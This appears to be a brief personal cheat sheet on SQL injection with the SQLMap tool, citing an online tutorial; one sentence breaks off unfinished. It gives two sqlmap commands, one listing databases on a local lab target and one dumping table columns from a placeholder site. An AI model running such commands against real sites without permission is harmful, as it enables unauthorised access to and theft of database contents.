## SQL injection with SQLMap

SQLMap is a loud 

Command to show the databases at a vulnerable site:

```sqlmap -u http://127.0.0.1:8090/less-1/?-d=1 --dbs```

Command to show entries in table in database

```python sqlmap.py -u "http://www.site.com/section.php?id=51" --columns -D databas -T table```

Source:

https://www.binarytides.com/sqlmap-hacking-tutorial/